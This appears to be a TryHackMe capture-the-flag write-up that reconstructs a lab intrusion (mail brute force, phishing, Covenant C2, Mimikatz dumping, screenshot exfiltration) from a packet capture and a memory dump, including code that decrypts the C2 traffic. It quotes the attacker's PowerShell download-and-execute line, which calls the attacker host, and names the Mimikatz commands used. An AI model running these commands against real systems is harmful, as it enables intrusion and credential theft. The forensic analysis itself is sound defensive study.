# TryHackMe: Event Horizon — Writeup

## Room premise

Tom and Dom crossed over the Event Horizon, and an attacker took something with them.
The room gives you one evidence zip (`evidence-1724741326043.zip`) containing:

| File | Size | What it is |
|---|---|---|
| `traffic.pcapng` | 7.5 MB | Network capture between the attacker (`10.0.2.45`, Kali) and the victim (`10.0.2.46`, Windows Server 2019 / mail server) |
| `powershell.DMP` | 270 MB | Process memory dump of the victim's `powershell.exe` that ran the implant |

The job is to rebuild the whole attack chain: the mail brute force, the phishing email,
the stager, the Covenant C2 session, and what the attacker did after compromise.

## Tools used

- `tshark` (conversation stats, stream following, HTTP object export)
- Python 3 with `pycryptodome` (AES-CBC, HMAC-SHA256, RSA-OAEP)
- `strings -el` (UTF-16 strings from the .NET stager)

---

## 1. Triage the capture

```bash
tshark -r traffic.pcapng -q -z conv,tcp
tshark -r traffic.pcapng -q -z io,phs
```

What stands out:

| Traffic | Meaning |
|---|---|
| `10.0.2.45 → .46` one SYN to many ports | Port scan (53, 25, 80, 110, 139, 445, 587, 143, 88 …) |
| ~18 parallel POP3 (`110`) sessions | Password brute force against the mail server |
| One SMTP (`25`) session | Attacker sends an email |
| `.46 → .45:80` | Victim downloads a script from the attacker |
| `.46 → .45:8081` (2,000+ frames, ~4 MB) | C2 channel |

## 2. Q1 — Email credentials (POP3 brute force)

All but one POP3 session is a stream of `-ERR Invalid user name or password.` Follow the
stream that ends differently:

```bash
tshark -r traffic.pcapng -q -z follow,tcp,ascii,1486
```

```
USER tom.dom@eventhorizon.thm
PASS password
+OK Mailbox locked and ready
```

The SMTP session confirms it. `AUTH LOGIN` sends base64
`dG9tLmRvbUBldmVudGhvcml6b24udGht` / `cGFzc3dvcmQ=` → `tom.dom@eventhorizon.thm` / `password`.

**Answer:** `tom.dom@eventhorizon.thm:password`

## 3. Q2 — Body of the attacker's email (SMTP)

Follow the SMTP stream (client port `54248`). The attacker used `sendEmail-1.56` from
`kali`, sending **from** `tom.dom@` **to** `dom.mark@`, subject `Event Horizon`, with a
`text/plain` part and an `eventhorizon.ps1` attachment.

**Answer:**
`Tom! I have done it! I have found the mass of the black hole we found! Run this script as the AdministratOr! Your BEst friend DOm`

(The odd capitals in *AdministratOr*, *BEst* and *DOm* look like a stylistic hint and aren't part of the answer.)

## 4. Q3 — Command that started the malicious download

Base64-decode the `eventhorizon.ps1` attachment. Most of it is a harmless
Schwarzschild-radius / black-hole-mass calculator. The last line is the payload:

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.0.2.45/radius.ps1')
```

**Answer:** `IEX(New-Object Net.WebClient).downloadString('http://10.0.2.45/radius.ps1')`

## 5. Q4 — Initial AES key (Covenant stager)

Export the HTTP objects to recover `radius.ps1`:

```bash
mkdir http && tshark -r traffic.pcapng --export-objects http,http
```

`radius.ps1` is the standard Covenant PowerShell launcher:
`[Convert]::FromBase64String(...)` → `DeflateStream` → `[Reflection.Assembly]::Load(...).EntryPoint.Invoke(...)`.
Inflate it yourself (raw deflate, `wbits=-15`) and cut from the `MZ` header to get the .NET stager:

```python
import re, base64, zlib
s = open('http/radius.ps1').read()
b = re.search(r"FromBase64String\('([^']+)'", s).group(1)
pe = zlib.decompress(base64.b64decode(b), -15)
open('stager.exe', 'wb').write(pe[pe.find(b'MZ'):])
```

```bash
strings -el stager.exe
```

This gives the full GruntStager config (the type names `GruntStager` and `CovenantCertHash` confirm it's **Covenant**):

| Field | Value |
|---|---|
| C2 URL | `http://10.0.2.45:8081` |
| URIs | `/en-us/index.html`, `/en-us/docs.html`, `/en-us/test.html` |
| Cookie | `ASPSESSIONID={GUID}; SESSIONID=1552332971750` |
| Request format | `i=a19ea…&data={0}&session=75db-…` |
| Response format | HTML page with `// Hello World! {0}` |
| GUID prefix | `56f236e520` |
| **AES key** | `l86TfRDvvJMtXWxr1PSoh1QlXHnZnLwn+wz+aYy3/s8=` |

**Answer:** `l86TfRDvvJMtXWxr1PSoh1QlXHnZnLwn+wz+aYy3/s8=`

## 6. Decrypting the Covenant C2 channel

### How the Covenant key exchange works

Each C2 message is base64 JSON:
`{"GUID","Type","Meta","IV","EncryptedMessage","HMAC"}`. The message is AES-256-CBC
(PKCS7), and the HMAC is `HMAC-SHA256(key, ciphertext)` (the IV is **not** included).

| Stage | Direction | Key | Contents |
|---|---|---|---|
| Stage0 | Grunt → C2 | Initial key | Grunt's fresh **RSA public key** (XML) |
| Stage0 | C2 → Grunt | Initial key | **Session key**, RSA-OAEP-encrypted to that public key |
| Stage1/2 | both | Session key | Challenge/response, then the full Grunt assembly |
| Tasking | both | Session key | Tasks and their output |

The initial key alone only opens Stage0. To get the session key you need the Grunt's
**RSA private key**, which only ever lived in the victim's PowerShell process, so you
need the memory dump.

### Parse the C2 messages

Pull out every `data=` value (requests) and every `// Hello World! …` value (responses) on port 8081:

```python
# c2parse.py
import subprocess, re, base64, json, sys, urllib.parse
out = subprocess.run(['tshark','-r',sys.argv[1],'-Y','tcp.port==8081 && http','-T','json',
      '-e','frame.number','-e','http.request.method','-e','http.file_data'],
      capture_output=True, text=True).stdout
msgs = []
for p in json.loads(out):
    f = p['_source']['layers']; fn = f['frame.number'][0]
    body = f.get('http.file_data', [''])[0]
    try: body = bytes.fromhex(body.replace(':','')).decode()
    except: pass
    req = 'http.request.method' in f
    m = re.search(r'data=([^&]+)', body) if req else re.search(r'// Hello World! (\S+)', body)
    if not m: continue
    j = json.loads(base64.b64decode(urllib.parse.unquote(m.group(1))))
    msgs.append((fn, 'REQ' if req else 'RESP', j))
json.dump(msgs, open('msgs.json', 'w'))
```

Decrypting frame 4742 with the initial key (the HMAC checks out) gives:

```
<RSAKeyValue><Modulus>uu9b7lb3AED0j5r+…JVXQ==</Modulus><Exponent>AQAB</Exponent></RSAKeyValue>
```

Frame 4745 (the server's reply) decrypts to 256 bytes of RSA ciphertext, which is the wrapped session key.

### Recover the RSA private key from `powershell.DMP`

The private key isn't in the dump as XML (`<D>` / `<P>` aren't there). It's held in
CryptoAPI's native `RSA2` key-blob format, where the modulus and primes are stored
**little-endian**. The modulus shows up 4× little-endian and 3× big-endian. Scan ±4 KB around each
copy for a 128-byte value that divides `n`:

```python
# rsa2.py
import re, base64
from Crypto.PublicKey import RSA
d = open('powershell.DMP','rb').read()
n = int.from_bytes(base64.b64decode('<Modulus from Stage0>'), 'big')
for pat, endian in [(n.to_bytes(256,'little'),'little'), (n.to_bytes(256,'big'),'big')]:
    for m in re.finditer(re.escape(pat), d):
        for off in range(max(0,m.start()-4096), m.start()+4096-128, 4):
            p = int.from_bytes(d[off:off+128], endian)
            if p > 1 and n % p == 0:
                q = n // p; e = 65537; dd = pow(e, -1, (p-1)*(q-1))
                open('priv.pem','wb').write(RSA.construct((n,e,dd,p,q)).export_key())
                raise SystemExit(f'p @ {off} ({endian})')
```

Result: `p` found at offset `39915503` (little-endian), so the full private key is rebuilt.

### Unwrap the session key and decrypt everything

```python
import json, base64, hmac, hashlib
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.PublicKey import RSA
msgs = json.load(open('msgs.json'))
K = base64.b64decode('l86TfRDvvJMtXWxr1PSoh1QlXHnZnLwn+wz+aYy3/s8=')
def dec(j, k):
    iv, ct = base64.b64decode(j['IV']), base64.b64decode(j['EncryptedMessage'])
    assert hmac.new(k, ct, hashlib.sha256).digest() == base64.b64decode(j['HMAC'])
    pt = AES.new(k, AES.MODE_CBC, iv).decrypt(ct); return pt[:-pt[-1]]
SK = PKCS1_OAEP.new(RSA.import_key(open('priv.pem','rb').read())).decrypt(dec(msgs[1][2], K))
for fn, kind, j in msgs[2:]:
    open(f'dec/{fn}.bin','wb').write(dec(j, SK))
```

Session key: `F82MU9CwZGGGgYkTwUCiAbtcr+6HHp5hrZTLVmFLJ1E=`. Every later message passes HMAC.

### Decrypted C2 timeline

| Frame | Dir | Contents |
|---|---|---|
| 4749 / 4751 / 4755 | ↔ | Stage1 challenge/response (4-byte nonces) |
| 4797 | C2 → | Stage2: full Grunt .NET assembly (`MZ…`) |
| 4804 | → C2 | Check-in: `userDomainName: EVENTHORIZON`, `userName: Administrator`, `integrity: 3` (High), process `powershell` |
| 4855 | C2 → | Task (Assembly) |
| 4866 | → C2 | Output: `EVENTHORIZON\Administrator` (whoami) |
| 6202 | C2 → | Task: ~1 MB assembly (Mimikatz) |
| 6212 | → C2 | Mimikatz output |
| 6265 | C2 → | Task: screenshot assembly |
| 6826 + 6837 | → C2 | Screenshot PNG, split across two messages (status `2` = partial, `3` = complete) |

## 7. Q5 — Administrator NTLM hash

Frame 6212 is Mimikatz `token::elevate` (to SYSTEM), then `lsadump::sam`:

```
Domain : WIN-SKOQ4PBDU0C
SysKey : 7d36208750229adfc967b493e2162f60
RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: 13b1e64400203ecf38b1fdea2b11a09f
```

**Answer:** `13b1e64400203ecf38b1fdea2b11a09f`

## 8. Q6 — Flag

Join the `output` fields of frames 6826 and 6837, then base64-decode them as one blob. The result is
a valid 815 KB PNG (it ends in `IEND`). It's a desktop screenshot whose black-hole
wallpaper has the flag on it.

```python
a = json.loads(open('dec/6826.bin').read())['output']
b = json.loads(open('dec/6837.bin').read())['output']
open('shot.png','wb').write(base64.b64decode(a + b))
```

**Answer:** `FLAG{ABOVE_AND_B3YOND_THE_EVENT_HORIZON}`

---

## Answers

| # | Question | Answer |
|---|---|---|
| 1 | Email credentials | `tom.dom@eventhorizon.thm:password` |
| 2 | Email body | `Tom! I have done it! I have found the mass of the black hole we found! Run this script as the AdministratOr! Your BEst friend DOm` |
| 3 | Download command | `IEX(New-Object Net.WebClient).downloadString('http://10.0.2.45/radius.ps1')` |
| 4 | Initial AES key | `l86TfRDvvJMtXWxr1PSoh1QlXHnZnLwn+wz+aYy3/s8=` |
| 5 | Administrator NTLM | `13b1e64400203ecf38b1fdea2b11a09f` |
| 6 | Flag | `FLAG{ABOVE_AND_B3YOND_THE_EVENT_HORIZON}` |

## Attack chain summary

```
Port scan → POP3 brute force (tom.dom:password)
  → SMTP phish from tom.dom to dom.mark with eventhorizon.ps1
    → IEX download of radius.ps1 (Covenant launcher, deflate+base64 .NET stager)
      → Grunt check-in over HTTP :8081 as EVENTHORIZON\Administrator (High integrity)
        → whoami → Mimikatz token::elevate + lsadump::sam → screenshot exfil
```

## Key takeaways

- **Covenant's initial key only protects Stage0.** You need the Grunt's ephemeral RSA private
  key, which means process memory, to unwrap the session key and read any real tasking.
- **.NET RSA keys can sit in memory as CryptoAPI `RSA2` blobs (little-endian), not XML.**
  Search for the known modulus in both byte orders and test nearby chunks as factors of `n`.
  It's quick and needs no Volatility profile.
- **Covenant's HMAC covers the ciphertext only**, not IV‖ciphertext. That makes it a cheap
  check that a candidate key is correct.
- Large Covenant outputs are split across several messages (`status 2` partial,
  `3` complete). Join the base64 before decoding.
